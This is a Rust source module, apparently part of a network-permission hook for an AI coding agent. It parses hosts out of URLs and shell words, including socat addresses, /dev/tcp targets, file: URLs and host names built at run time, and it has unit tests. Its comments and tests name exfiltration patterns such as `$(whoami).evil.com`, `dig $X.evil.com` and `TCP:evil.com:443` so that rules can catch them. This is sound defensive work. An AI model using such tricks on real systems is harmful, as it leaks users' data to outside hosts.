//! Host names in URLs and shell words: one parser for every action kind.
//!
//! A host is reported lowercase, without userinfo, port, trailing dot or IPv6
//! brackets (`http://User@[::1]:8080/` → `::1`). Net rules match that form.
//!
//! Two entry points differ only in how much evidence they need:
//! - [`of_url`]: the caller knows the text is a URL (`WebFetch`, MCP `url`
//!   arguments), so any non-empty host counts, including `localhost`,
//!   numeric forms such as `2130706433` and IPv6 literals.
//! - [`of_word`]: a shell word that may or may not be a host. With a scheme
//!   it is a URL and gets the same treatment; without one it must look like a
//!   dotted name with a known top-level domain, or an IPv4 address, so that
//!   `fix.bug` and `main.rs` stay words.

use crate::shell::tables::{FILE_EXTENSIONS, KNOWN_TLDS};

mod canonical;
pub(crate) mod data;
pub(crate) mod web;

pub(crate) use canonical::{canonical, parents};

/// Whether `host` is a domain name a fetch may name: dotted, ending in a
/// letters-only top-level label, with no all-digit label. IP literals in any
/// spelling (`2852039166`, `0x7f000001`, `[::1]`, `203.0.113.7`) and
/// single-label names (`intranet`, `localhost`) stay `net` (ADR-035, ADR-047).
pub(crate) fn fetchable(host: &str) -> bool {
    let labels: Vec<&str> = host.trim_end_matches('.').split('.').collect();
    labels.len() >= 2
        && labels.iter().all(|l| {
            !l.is_empty()
                && !l.chars().all(|c| c.is_ascii_digit())
                && l.chars()
                    .all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_')
        })
        && labels
            .last()
            .is_some_and(|tld| tld.chars().all(|c| c.is_ascii_alphabetic()))
}

/// Whether `host`, as this module reports one, is this machine: `localhost`, a
/// name under it, `127.0.0.0/8` or `::1`. Any other spelling of a loopback
/// address (`2130706433`, `0x7f000001`) is not recognised, so it is treated as
/// leaving the machine.
pub(crate) fn is_loopback(host: &str) -> bool {
    let host = host.trim_end_matches('.').to_ascii_lowercase();
    host == "localhost"
        || host.ends_with(".localhost")
        || host
            .parse::<core::net::IpAddr>()
            .is_ok_and(|ip| ip.is_loopback())
}

/// Longest DNS name in text form, without the trailing dot (RFC 1035 §2.3.4).
pub const MAX_DNS_NAME_LEN: usize = 253;

/// Longest label of a DNS name (RFC 1035 §2.3.4).
pub const MAX_DNS_LABEL_LEN: usize = 63;

/// The host part and port of a `net` or `fetch` pattern written `host:port`
/// (`api.example.com:8443`, `*.example.com:8443`, `10.0.0.5:5432`): exactly one
/// `:`, then a port of 1 to 65535 in decimal digits with no sign and no leading
/// zero. `None` for any other pattern: one without a port, an IPv6 address
/// (more than one `:`, which takes no port), or a port written another way
/// ([`malformed_port_pattern`]). A leading `!` (an exclusion) is not part of it.
#[must_use]
pub fn port_pattern(pattern: &str) -> Option<(&str, u16)> {
    let (host, port) = pattern.split_once(':')?;
    if host.is_empty() || port.contains(':') {
        return None;
    }
    port_number(port).map(|port| (host, port))
}

/// A port in decimal digits, 1 to 65535, without a sign or a leading zero.
fn port_number(text: &str) -> Option<u16> {
    let digits = !text.is_empty() && text.bytes().all(|b| b.is_ascii_digit());
    (digits && !text.starts_with('0'))
        .then(|| text.parse::<u16>().ok())
        .flatten()
}

/// Whether a `net` or `fetch` pattern reads as `host:port` but its port is not
/// one [`port_pattern`] accepts (`example.com:*`, `example.com:0`,
/// `example.com:08443`), or names an IPv6 address with a port (`[::1]:8443`):
/// such a pattern matches no host the hook or the proxy sees. A pattern whose
/// part before the one `:` is hex digits and globs (`fe80:*`) is an IPv6 glob.
#[must_use]
pub fn malformed_port_pattern(pattern: &str) -> bool {
    let body = pattern.strip_prefix('!').unwrap_or(pattern);
    if body.starts_with('[') && body.contains("]:") {
        return true;
    }
    let Some((host, port)) = body.split_once(':') else {
        return false;
    };
    let ipv6_glob = host
        .chars()
        .all(|c| c.is_ascii_hexdigit() || "*?[]{},".contains(c));
    !port.contains(':') && !ipv6_glob && port_number(port).is_none()
}

/// Host of a URL, with or without its scheme.
#[must_use]
pub fn of_url(url: &str) -> Option<String> {
    let rest = url.split_once("://").map_or(url, |(_, r)| r);
    authority_host(rest)
}

/// The local path a `file:` URL names (`file:///p`, `file://localhost/p`,
/// `FILE:/p`), percent-decoded, also as the value of `--opt=URL`. Programs that
/// fetch URLs (`curl`, `wget`, `git`) read that file.
#[must_use]
pub fn file_url_path(token: &str) -> Option<String> {
    let url = match token.split_once('=') {
        Some((option, value)) if option.starts_with('-') => value,
        _ => token,
    };
    let scheme = url.get(..5)?;
    if !scheme.eq_ignore_ascii_case("file:") {
        return None;
    }
    let rest = &url[5..];
    let path = match rest.strip_prefix("//") {
        Some(authority_and_path) => &authority_and_path[authority_and_path.find('/')?..],
        None => rest,
    };
    let path = path.split(['?', '#']).next().unwrap_or(path);
    (path.starts_with('/') || path.starts_with('~')).then(|| percent_decode(path))
}

/// `%2e` → `.`; a `%` not followed by two hex digits stays as it is.
fn percent_decode(text: &str) -> String {
    let bytes = text.as_bytes();
    let mut out = Vec::with_capacity(bytes.len());
    let mut i = 0;
    while i < bytes.len() {
        let hex = |b: u8| (b as char).to_digit(16);
        if bytes[i] == b'%'
            && let (Some(hi), Some(lo)) = (
                bytes.get(i + 1).copied().and_then(hex),
                bytes.get(i + 2).copied().and_then(hex),
            )
        {
            // two hex digits: always a byte
            out.extend(u8::try_from(hi * 16 + lo).ok());
            i += 3;
        } else {
            out.push(bytes[i]);
            i += 1;
        }
    }
    String::from_utf8_lossy(&out).into_owned()
}

/// Host named by one shell word, if the word is evidently a network address.
#[must_use]
pub fn of_word(token: &str) -> Option<String> {
    match token.split_once("://") {
        Some((scheme, rest)) => {
            let valid = !scheme.is_empty()
                && scheme
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || matches!(c, '+' | '-' | '.'));
            if valid { authority_host(rest) } else { None }
        }
        None if token.starts_with(['-', '.', '=']) => None,
        None => authority_host(token).filter(|h| looks_like_bare_host(h)),
    }
}

/// Host named by an argument of `program`: [`of_word`], after taking off the address
/// type `socat` puts in front of a host (`TCP:evil.com:443`, `OPENSSL:evil.com:443`).
#[must_use]
pub fn of_argument(program: &str, token: &str) -> Option<String> {
    let address = match token.split_once(':') {
        Some((kind, rest))
            if program == "socat"
                && !kind.is_empty()
                && kind.len() <= 16
                && kind.chars().all(|c| c.is_ascii_alphanumeric() || c == '-') =>
        {
            rest
        }
        _ => token,
    };
    of_word(address)
}

/// The fixed end of a host name the shell builds at run time, as an argument
/// of a program that names hosts: `$(whoami).evil.com`, `${X}.evil.com`,
/// `x-$(id -u).evil.com` all name a subdomain of `evil.com`, which is where
/// the lookup goes and what a DNS query carries the built part to. `None`
/// when nothing after the last expansion is a host (`$X`, `$X.json`).
#[must_use]
pub(crate) fn of_built_word(token: &str) -> Option<String> {
    if !token.contains(['$', '`']) {
        return None;
    }
    let cut = token.rfind(['$', ')', '}', '`'])?;
    let mut tail = &token[cut + 1..];
    if token.as_bytes().get(cut) == Some(&b'$') {
        // `$NAME.evil.com`: the variable's name is not part of the host
        tail = tail.trim_start_matches(|c: char| c.is_ascii_alphanumeric() || c == '_');
    }
    of_word(tail.strip_prefix('.')?)
}

/// Programs that send HTTP requests: a URL is their argument, and a variable
/// in it could also hold options, so the request's verdict is the one its
/// words give as written (`shell/commands/fetch.rs`).
const HTTP_CLIENTS: &[&str] = &[
    "curl", "wget", "wget2", "http", "https", "xh", "curlie", "aria2c",
];

/// [`of_built_word`] for an argument of `program`, a program that names
/// hosts, when the name is a connection to that host: a command's output in
/// it (`$(…)`, backticks) for every such program, and a variable for one
/// that is no HTTP client (`dig $X.evil.com`). An HTTP request with a plain
/// variable in its host (`curl https://$BUCKET.s3.amazonaws.com/x`) is left
/// as it was decided before, as the URL written out would defer (ADR-102).
#[must_use]
pub(crate) fn of_built_argument(program: &str, token: &str) -> Option<String> {
    let by_command = token.contains("$(") || token.contains('`');
    if !by_command && HTTP_CLIENTS.contains(&program) {
        return None;
    }
    of_built_word(token)
}

/// Host of a redirection target `/dev/tcp/HOST/PORT` or `/dev/udp/HOST/PORT`,
/// which bash and ksh open as a network connection instead of a file. Only that
/// exact spelling counts, as in bash: `/dev/../dev/tcp/…` is a path. A host the
/// line does not show (`$H`) is kept as written, so no allow rule names it.
pub(crate) fn of_dev_socket(target: &str) -> Option<String> {
    let rest = target
        .strip_prefix("/dev/tcp/")
        .or_else(|| target.strip_prefix("/dev/udp/"))?;
    let (host, port) = rest.split_once('/')?;
    let host = host
        .trim_start_matches('[')
        .trim_end_matches(']')
        .trim_end_matches('.');
    (!host.is_empty() && !port.is_empty()).then(|| host.to_ascii_lowercase())
}

/// `[userinfo@]host[:port]` up to the first `/`, `?` or `#`. `_` is kept: DNS
/// itself allows it and resolvers look such names up (`a_b.evil.com`), so a
/// rule must still see the host.
fn authority_host(rest: &str) -> Option<String> {
    let authority = rest.split(['/', '?', '#']).next()?;
    let host_port = authority.rsplit('@').next()?;
    let host = if let Some(bracketed) = host_port.strip_prefix('[') {
        bracketed.split(']').next()?
    } else {
        host_port.split(':').next()?
    };
    let host = host.trim_end_matches('.');
    let valid = !host.is_empty()
        && !host.starts_with('.')
        && !host.contains("..")
        && host
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '.' | '_' | ':' | '%'));
    valid.then(|| host.to_ascii_lowercase())
}

/// Without a scheme only dotted names under a known TLD and IPv4 literals count.
/// A registrable name (the last two labels) never holds `_`, so `my_pkg.io`
/// stays a word, but a subdomain may: `a_b.evil.com` is a host.
fn looks_like_bare_host(host: &str) -> bool {
    if host.contains(':') || !host.contains('.') {
        return false;
    }
    let labels: Vec<&str> = host.split('.').collect();
    if labels.iter().rev().take(2).any(|l| l.contains('_')) {
        return false;
    }
    if labels.len() == 4 && labels.iter().all(|o| o.parse::<u8>().is_ok()) {
        return true;
    }
    let tld = labels.last().copied().unwrap_or_default();
    (2..=24).contains(&tld.len())
        && tld.chars().all(|c| c.is_ascii_alphabetic())
        && KNOWN_TLDS.contains(&tld)
        && !FILE_EXTENSIONS.contains(&tld)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn urls_report_every_host_form() {
        for (url, host) in [
            ("https://Api.GitHub.com/x?y#z", "api.github.com"),
            ("http://user:pw@evil.com:8443/", "evil.com"),
            ("http://localhost:8080/x", "localhost"),
            ("http://intranet/x", "intranet"),
            ("http://[::1]:8080/x", "::1"),
            ("http://[FE80::1%25en0]/", "fe80::1%25en0"),
            ("http://2130706433/", "2130706433"),
            ("http://0x7f000001/", "0x7f000001"),
            ("http://127.1/", "127.1"),
            ("example.com/path", "example.com"),
            ("http://evil.com./", "evil.com"),
            ("http://my_host.com/", "my_host.com"),
        ] {
            assert_eq!(of_url(url).as_deref(), Some(host), "{url}");
            assert_eq!(of_word(url).as_deref(), Some(host), "{url}");
        }
        for url in ["https://", "http:///x", "http://..evil/", "http://a b/"] {
            assert_eq!(of_url(url), None, "{url}");
        }
    }

    #[test]
    fn port_patterns_are_read_strictly() {
        for (pattern, want) in [
            ("api.example.com:8443", Some(("api.example.com", 8443))),
            ("*.example.com:443", Some(("*.example.com", 443))),
            ("10.0.0.5:5432", Some(("10.0.0.5", 5432))),
            ("*:65535", Some(("*", 65535))),
            ("example.com", None),
            ("example.com:0", None),
            ("example.com:65536", None),
            ("example.com:+80", None),
            ("example.com:080", None),
            ("example.com:8*", None),
            ("example.com:", None),
            (":443", None),
            ("fd00::5", None),
            ("::1", None),
            ("[::1]:443", None),
        ] {
            assert_eq!(port_pattern(pattern), want, "{pattern}");
        }
        for malformed in [
            "example.com:*",
            "example.com:0",
            "!example.com:080",
            "example.com:https",
            "[fd00::5]:8443",
        ] {
            assert!(malformed_port_pattern(malformed), "{malformed}");
        }
        for fine in [
            "example.com",
            "example.com:8443",
            "fe80:*",
            "fd00::5",
            "*",
            "::1",
        ] {
            assert!(!malformed_port_pattern(fine), "{fine}");
        }
    }

    #[test]
    fn bare_words_need_a_known_tld_or_ipv4() {
        for (word, host) in [
            ("prod.example.com", "prod.example.com"),
            ("deploy@prod.example.com", "prod.example.com"),
            ("10.0.0.5", "10.0.0.5"),
            ("evil.com:443", "evil.com"),
            ("a_b.evil.com", "a_b.evil.com"),
            ("x_y.co.uk", "x_y.co.uk"),
        ] {
            assert_eq!(of_word(word).as_deref(), Some(host), "{word}");
        }
        for word in [
            "localhost",
            "fix.bug",
            "main.rs",
            "sys.version",
            "a.b.c",
            "-v",
            ".env",
            "=x",
            "::1",
            "my_host.com",
            "my_pkg.io",
            "test_main.rs",
            "app.my_mod.dev",
            "1.2.3",
        ] {
            assert_eq!(of_word(word), None, "{word}");
        }
    }
}
